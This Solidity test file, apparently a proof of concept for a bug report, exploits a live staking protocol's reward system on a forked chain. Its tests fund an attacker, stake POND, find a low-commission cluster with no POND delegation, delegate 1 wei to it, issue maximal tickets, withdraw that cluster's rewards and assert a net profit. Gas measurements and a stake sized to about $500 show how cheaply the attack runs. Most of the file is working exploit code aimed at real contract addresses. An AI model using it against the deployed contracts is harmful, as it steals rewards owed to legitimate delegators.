// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

interface Vm {
    function warp(uint256) external;
    function roll(uint256) external;
    function prank(address) external;
    function startPrank(address) external;
    function stopPrank() external;
    function label(address, string calldata) external;
    function etch(address, bytes calldata) external;
    function readFile(string calldata) external view returns (string memory);
}

contract MockArbGasInfo {
    function getPricesInArbGas() external pure returns (uint256, uint256, uint256) {
        return (115, 0, 20000);
    }
}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IReceiverStaking is IERC20 {
    function START_TIME() external view returns (uint256);
    function EPOCH_LENGTH() external view returns (uint256);
    function getCurrentEpoch() external view returns (uint256);
    function depositAndSetSigner(uint256 amount, address signer) external;
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function setSigner(address signer) external;
    function totalSupplyAt(uint256 snapshotId) external view returns (uint256);
    function balanceOfAt(address account, uint256 snapshotId) external view returns (uint256);
}

interface IStakeManager {
    function createStashAndDelegate(bytes32[] calldata tokens, uint256[] calldata amounts, address delegatedCluster) external;
    function createStash(bytes32[] calldata tokens, uint256[] calldata amounts) external returns (bytes32);
}

interface IRewardDelegators {
    function _updateRewards(address cluster) external;
    function withdrawRewards(address delegator, address cluster) external returns (uint256);
    function getClusterDelegation(address cluster, bytes32 tokenId) external view returns (uint256);
    function getDelegation(address cluster, address delegator, bytes32 tokenId) external view returns (uint256);
    function getAccRewardPerShare(address cluster, bytes32 tokenId) external view returns (uint256);
    function tokenList(uint256) external view returns (bytes32);
    function rewardFactor(bytes32) external view returns (uint256);
    function tokenWeights(bytes32) external view returns (uint128, uint128);
}

interface IClusterSelector {
    function START_TIME() external view returns (uint256);
    function EPOCH_LENGTH() external view returns (uint256);
    function getCurrentEpoch() external view returns (uint256);
    function getClusters(uint256 epoch) external view returns (address[] memory);
    function selectClusters() external returns (address[] memory);
}

interface IClusterRewards {
    function getRewardForEpoch(uint256 epoch, bytes32 networkId) external view returns (uint256);
    function issueTickets(bytes32 networkId, uint24 epoch, uint16[] calldata tickets) external;
    function clusterRewards(address cluster) external view returns (uint256);
    function totalRewardsPerEpoch() external view returns (uint256);
    function totalRewardWeight() external view returns (uint256);
    function rewardWeight(bytes32 networkId) external view returns (uint256);
    function isTicketsIssued(address receiver, uint256 epoch) external view returns (bool);
}

interface IClusterRegistry {
    function getCommission(address cluster) external view returns (uint256);
    function getRewardAddress(address cluster) external view returns (address);
    function isClusterValid(address cluster) external view returns (bool);
}

contract FreshExploitTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant POND = 0xdA0a57B710768ae17941a9Fa33f8B720c8bD9ddD;
    address constant MPOND = 0xC606157CdBEb8e0BDB273E40D6Ee96e151083194;
    address constant STAKE_MANAGER = 0xf90490186F370f324DEF2871F077668455f65253;
    address constant RECEIVER_STAKING = 0x298222e9f54396e70EE1EB2FB58aad4e7Da1f878;
    address constant REWARD_DELEGATORS = 0xfB1F3fFa0d9819Da45D4E91967D46fAF025aa1c3;
    address constant CLUSTER_REWARDS = 0xc2033B3Ea8C226461ac7408BA948806F09148788;
    address constant CLUSTER_SELECTOR = 0xf1E4c2d4B2996C7c34b5a6136861D7385Cb0E843;
    address constant CLUSTER_REGISTRY = 0x1f3Fe1E2a752cF6732C8be849a424482639EffC9;
    bytes32 constant POND_ID = 0x5802Add45f8Ec0A524470683E7295faaCc853f97cf4a8d3ffbaaf25ce0fd87c4;
    bytes32 constant MPOND_ID = 0x1635815984Abab0dBb9aFd77984DAd69C24bf3d711bc0ddb1e2d53ef2d523e5e;
    bytes32 constant ETH_ID = keccak256("ETH");
    address constant ATTACKER = address(0x00000000000000000000000000000000000A11cE);

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    receive() external payable {}

    function _setup() internal {
        address mockGasInfo = address(new MockArbGasInfo());
        vm.etch(address(0x000000000000000000000000000000000000006C), mockGasInfo.code);
    }

    function testA_FreshPin_5MPond() public {
        _setup();
        uint256 deposit = 5_000_000e18;
        uint256 startTime = IReceiverStaking(RECEIVER_STAKING).START_TIME();
        uint256 epochLen = IReceiverStaking(RECEIVER_STAKING).EPOCH_LENGTH();
        uint256 e0 = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
        emit log_named_uint("pin ts", block.timestamp);
        emit log_named_uint("e0", e0);
        vm.prank(POND);
        IERC20(POND).transfer(ATTACKER, deposit + 10e18);
        uint256 initialBal = IERC20(POND).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(RECEIVER_STAKING, deposit);
        IReceiverStaking(RECEIVER_STAKING).depositAndSetSigner(deposit, ATTACKER);
        emit log_named_uint("snapshot e0 after deposit", IReceiverStaking(RECEIVER_STAKING).balanceOfAt(ATTACKER, e0));
        vm.stopPrank();
        address target;
        uint256 targetEpoch;
        uint256 cur = e0;
        for (uint256 step = 0; step < 80 && target == address(0); step++) {
            (bool ok, ) = CLUSTER_SELECTOR.call(abi.encodeWithSignature("selectClusters()"));
            ok;
            uint256 nextEpochTs = startTime + cur * epochLen + 1;
            if (block.timestamp < nextEpochTs) {
                vm.warp(nextEpochTs);
                vm.roll(block.number + 1);
            }
            uint256 nowEpoch = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
            require(nowEpoch > cur, "epoch did not advance");
            try IClusterSelector(CLUSTER_SELECTOR).getClusters(cur) returns (address[] memory clusters) {
                uint256 bestComm = type(uint256).max;
                for (uint256 j = 0; j < clusters.length; j++) {
                    address c = clusters[j];
                    uint256 pondDel = IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(c, POND_ID);
                    uint256 mpondDel = IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(c, MPOND_ID);
                    if (pondDel == 0 && mpondDel > 0 && IClusterRegistry(CLUSTER_REGISTRY).isClusterValid(c)) {
                        uint256 comm = IClusterRegistry(CLUSTER_REGISTRY).getCommission(c);
                        if (comm < 100 && comm < bestComm) {
                            bestComm = comm; target = c; targetEpoch = cur;
                        }
                    }
                }
            } catch {}
            cur = nowEpoch;
        }
        require(target != address(0), "no target");
        emit log_named_address("target", target);
        emit log_named_uint("targetEpoch", targetEpoch);
        emit log_named_uint("targetCommission", IClusterRegistry(CLUSTER_REGISTRY).getCommission(target));
        emit log_named_uint("attackerSnap", IReceiverStaking(RECEIVER_STAKING).balanceOfAt(ATTACKER, targetEpoch));
        emit log_named_uint("totalSnap", IReceiverStaking(RECEIVER_STAKING).totalSupplyAt(targetEpoch));
        emit log_named_uint("pendingBefore", IClusterRewards(CLUSTER_REWARDS).clusterRewards(target));
        // Delegate 1 wei
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(STAKE_MANAGER, type(uint256).max);
        bytes32[] memory ids = new bytes32[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = POND_ID; amounts[0] = 1;
        IStakeManager(STAKE_MANAGER).createStashAndDelegate(ids, amounts, target);
        vm.stopPrank();
        address[] memory selected = IClusterSelector(CLUSTER_SELECTOR).getClusters(targetEpoch);
        uint16[] memory tickets = new uint16[](selected.length - 1);
        for (uint256 j = 0; j + 1 < selected.length; j++) {
            if (selected[j] == target) tickets[j] = 65535;
        }
        vm.startPrank(ATTACKER);
        IClusterRewards(CLUSTER_REWARDS).issueTickets(ETH_ID, uint24(targetEpoch), tickets);
        uint256 balBefore = IERC20(POND).balanceOf(ATTACKER);
        IRewardDelegators(REWARD_DELEGATORS).withdrawRewards(ATTACKER, target);
        uint256 reward = IERC20(POND).balanceOf(ATTACKER) - balBefore;
        IReceiverStaking(RECEIVER_STAKING).withdraw(deposit);
        vm.stopPrank();
        uint256 finalBal = IERC20(POND).balanceOf(ATTACKER);
        emit log_named_uint("reward", reward);
        emit log_named_uint("netProfit", finalBal - initialBal);
        require(finalBal > initialBal, "not profitable");
    }

    function testB_FreshPin_ScaledStake() public {
        _setup();
        // 598,000 POND ~ $500 at live UniV2 price; exact figure computed in evidence
        uint256 deposit = 598_000e18;
        uint256 startTime = IReceiverStaking(RECEIVER_STAKING).START_TIME();
        uint256 epochLen = IReceiverStaking(RECEIVER_STAKING).EPOCH_LENGTH();
        uint256 e0 = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
        vm.prank(POND);
        IERC20(POND).transfer(ATTACKER, deposit + 10e18);
        uint256 initialBal = IERC20(POND).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(RECEIVER_STAKING, deposit);
        IReceiverStaking(RECEIVER_STAKING).depositAndSetSigner(deposit, ATTACKER);
        vm.stopPrank();
        address target;
        uint256 targetEpoch;
        uint256 cur = e0;
        for (uint256 step = 0; step < 80 && target == address(0); step++) {
            (bool ok, ) = CLUSTER_SELECTOR.call(abi.encodeWithSignature("selectClusters()"));
            ok;
            uint256 nextEpochTs = startTime + cur * epochLen + 1;
            if (block.timestamp < nextEpochTs) {
                vm.warp(nextEpochTs);
                vm.roll(block.number + 1);
            }
            uint256 nowEpoch = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
            try IClusterSelector(CLUSTER_SELECTOR).getClusters(cur) returns (address[] memory clusters) {
                uint256 bestComm = type(uint256).max;
                for (uint256 j = 0; j < clusters.length; j++) {
                    address c = clusters[j];
                    uint256 pondDel = IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(c, POND_ID);
                    uint256 mpondDel = IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(c, MPOND_ID);
                    if (pondDel == 0 && mpondDel > 0 && IClusterRegistry(CLUSTER_REGISTRY).isClusterValid(c)) {
                        uint256 comm = IClusterRegistry(CLUSTER_REGISTRY).getCommission(c);
                        if (comm < 100 && comm < bestComm) { bestComm = comm; target = c; targetEpoch = cur; }
                    }
                }
            } catch {}
            cur = nowEpoch;
        }
        require(target != address(0), "no target");
        emit log_named_address("target", target);
        emit log_named_uint("targetEpoch", targetEpoch);
        emit log_named_uint("attackerSnap", IReceiverStaking(RECEIVER_STAKING).balanceOfAt(ATTACKER, targetEpoch));
        emit log_named_uint("totalSnap", IReceiverStaking(RECEIVER_STAKING).totalSupplyAt(targetEpoch));
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(STAKE_MANAGER, type(uint256).max);
        bytes32[] memory ids = new bytes32[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = POND_ID; amounts[0] = 1;
        IStakeManager(STAKE_MANAGER).createStashAndDelegate(ids, amounts, target);
        vm.stopPrank();
        address[] memory selected = IClusterSelector(CLUSTER_SELECTOR).getClusters(targetEpoch);
        uint16[] memory tickets = new uint16[](selected.length - 1);
        for (uint256 j = 0; j + 1 < selected.length; j++) {
            if (selected[j] == target) tickets[j] = 65535;
        }
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        IClusterRewards(CLUSTER_REWARDS).issueTickets(ETH_ID, uint24(targetEpoch), tickets);
        emit log_named_uint("gasIssueTickets", g0 - gasleft());
        uint256 balBefore = IERC20(POND).balanceOf(ATTACKER);
        g0 = gasleft();
        IRewardDelegators(REWARD_DELEGATORS).withdrawRewards(ATTACKER, target);
        emit log_named_uint("gasWithdrawRewards", g0 - gasleft());
        uint256 reward = IERC20(POND).balanceOf(ATTACKER) - balBefore;
        g0 = gasleft();
        IReceiverStaking(RECEIVER_STAKING).withdraw(deposit);
        emit log_named_uint("gasWithdrawStake", g0 - gasleft());
        vm.stopPrank();
        uint256 finalBal = IERC20(POND).balanceOf(ATTACKER);
        emit log_named_uint("reward", reward);
        emit log_named_uint("netProfit", finalBal - initialBal);
        require(finalBal > initialBal, "not profitable");
    }

    function testE_FreshPin_PlanStake() public {
        _setup();
        // 598,000 POND ~ $500 at live UniV2 price; exact figure computed in evidence
        uint256 deposit = 573824940364821200000000;
        uint256 startTime = IReceiverStaking(RECEIVER_STAKING).START_TIME();
        uint256 epochLen = IReceiverStaking(RECEIVER_STAKING).EPOCH_LENGTH();
        uint256 e0 = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
        vm.prank(POND);
        IERC20(POND).transfer(ATTACKER, deposit + 10e18);
        uint256 initialBal = IERC20(POND).balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(RECEIVER_STAKING, deposit);
        IReceiverStaking(RECEIVER_STAKING).depositAndSetSigner(deposit, ATTACKER);
        vm.stopPrank();
        address target;
        uint256 targetEpoch;
        uint256 cur = e0;
        for (uint256 step = 0; step < 80 && target == address(0); step++) {
            (bool ok, ) = CLUSTER_SELECTOR.call(abi.encodeWithSignature("selectClusters()"));
            ok;
            uint256 nextEpochTs = startTime + cur * epochLen + 1;
            if (block.timestamp < nextEpochTs) {
                vm.warp(nextEpochTs);
                vm.roll(block.number + 1);
            }
            uint256 nowEpoch = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
            try IClusterSelector(CLUSTER_SELECTOR).getClusters(cur) returns (address[] memory clusters) {
                uint256 bestComm = type(uint256).max;
                for (uint256 j = 0; j < clusters.length; j++) {
                    address c = clusters[j];
                    uint256 pondDel = IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(c, POND_ID);
                    uint256 mpondDel = IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(c, MPOND_ID);
                    if (pondDel == 0 && mpondDel > 0 && IClusterRegistry(CLUSTER_REGISTRY).isClusterValid(c)) {
                        uint256 comm = IClusterRegistry(CLUSTER_REGISTRY).getCommission(c);
                        if (comm < 100 && comm < bestComm) { bestComm = comm; target = c; targetEpoch = cur; }
                    }
                }
            } catch {}
            cur = nowEpoch;
        }
        require(target != address(0), "no target");
        emit log_named_address("target", target);
        emit log_named_uint("targetEpoch", targetEpoch);
        emit log_named_uint("attackerSnap", IReceiverStaking(RECEIVER_STAKING).balanceOfAt(ATTACKER, targetEpoch));
        emit log_named_uint("totalSnap", IReceiverStaking(RECEIVER_STAKING).totalSupplyAt(targetEpoch));
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(STAKE_MANAGER, type(uint256).max);
        bytes32[] memory ids = new bytes32[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = POND_ID; amounts[0] = 1;
        IStakeManager(STAKE_MANAGER).createStashAndDelegate(ids, amounts, target);
        vm.stopPrank();
        address[] memory selected = IClusterSelector(CLUSTER_SELECTOR).getClusters(targetEpoch);
        uint16[] memory tickets = new uint16[](selected.length - 1);
        for (uint256 j = 0; j + 1 < selected.length; j++) {
            if (selected[j] == target) tickets[j] = 65535;
        }
        vm.startPrank(ATTACKER);
        uint256 g0 = gasleft();
        IClusterRewards(CLUSTER_REWARDS).issueTickets(ETH_ID, uint24(targetEpoch), tickets);
        emit log_named_uint("gasIssueTickets", g0 - gasleft());
        uint256 balBefore = IERC20(POND).balanceOf(ATTACKER);
        g0 = gasleft();
        IRewardDelegators(REWARD_DELEGATORS).withdrawRewards(ATTACKER, target);
        emit log_named_uint("gasWithdrawRewards", g0 - gasleft());
        uint256 reward = IERC20(POND).balanceOf(ATTACKER) - balBefore;
        g0 = gasleft();
        IReceiverStaking(RECEIVER_STAKING).withdraw(deposit);
        emit log_named_uint("gasWithdrawStake", g0 - gasleft());
        vm.stopPrank();
        uint256 finalBal = IERC20(POND).balanceOf(ATTACKER);
        emit log_named_uint("reward", reward);
        emit log_named_uint("netProfit", finalBal - initialBal);
        require(finalBal > initialBal, "not profitable");
    }

    function testC_SnapshotTimingAndNegativeControl() public {
        _setup();
        uint256 deposit = 1000e18;
        uint256 e0 = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
        uint256 startTime = IReceiverStaking(RECEIVER_STAKING).START_TIME();
        uint256 epochLen = IReceiverStaking(RECEIVER_STAKING).EPOCH_LENGTH();
        vm.prank(POND);
        IERC20(POND).transfer(ATTACKER, deposit + 2e18);
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(RECEIVER_STAKING, deposit);
        IReceiverStaking(RECEIVER_STAKING).depositAndSetSigner(deposit, ATTACKER);
        vm.stopPrank();
        emit log_named_uint("balAt e0", IReceiverStaking(RECEIVER_STAKING).balanceOfAt(ATTACKER, e0));
        vm.warp(startTime + (e0) * epochLen + 1);
        vm.roll(block.number + 1);
        emit log_named_uint("balAt e0+1", IReceiverStaking(RECEIVER_STAKING).balanceOfAt(ATTACKER, e0 + 1));
        emit log_named_uint("totalAt e0+1", IReceiverStaking(RECEIVER_STAKING).totalSupplyAt(e0 + 1));
        // Negative control: withdrawing rewards for target cluster with no POND delegation yields 0 to attacker
        vm.startPrank(ATTACKER);
        uint256 before = IERC20(POND).balanceOf(ATTACKER);
        IRewardDelegators(REWARD_DELEGATORS).withdrawRewards(ATTACKER, 0xbA21C226a076f1Edd85c8FD40AdDb66E9705f612);
        emit log_named_uint("negativeControlReward", IERC20(POND).balanceOf(ATTACKER) - before);
        vm.stopPrank();
    }

    function testD_GasMeasure() public {
        _setup();
        uint256 deposit = 598_000e18;
        uint256 startTime = IReceiverStaking(RECEIVER_STAKING).START_TIME();
        uint256 epochLen = IReceiverStaking(RECEIVER_STAKING).EPOCH_LENGTH();
        uint256 e0 = IReceiverStaking(RECEIVER_STAKING).getCurrentEpoch();
        vm.prank(POND);
        IERC20(POND).transfer(ATTACKER, deposit + 10e18);
        uint256 g;
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(RECEIVER_STAKING, deposit);
        g = gasleft(); IReceiverStaking(RECEIVER_STAKING).depositAndSetSigner(deposit, ATTACKER); emit log_named_uint("gas depositAndSetSigner", g - gasleft());
        vm.stopPrank();
        address target = 0xbA21C226a076f1Edd85c8FD40AdDb66E9705f612; // existing zero-POND candidate; _updateRewards runs
        g = gasleft();
        vm.startPrank(ATTACKER);
        IERC20(POND).approve(STAKE_MANAGER, type(uint256).max);
        bytes32[] memory ids = new bytes32[](1);
        uint256[] memory amounts = new uint256[](1);
        ids[0] = POND_ID; amounts[0] = 1;
        g = gasleft(); IStakeManager(STAKE_MANAGER).createStashAndDelegate(ids, amounts, target); emit log_named_uint("gas createStashAndDelegate", g - gasleft());
        vm.stopPrank();
        emit log_named_uint("targetPondAfter", IRewardDelegators(REWARD_DELEGATORS).getClusterDelegation(target, POND_ID));
    }
}
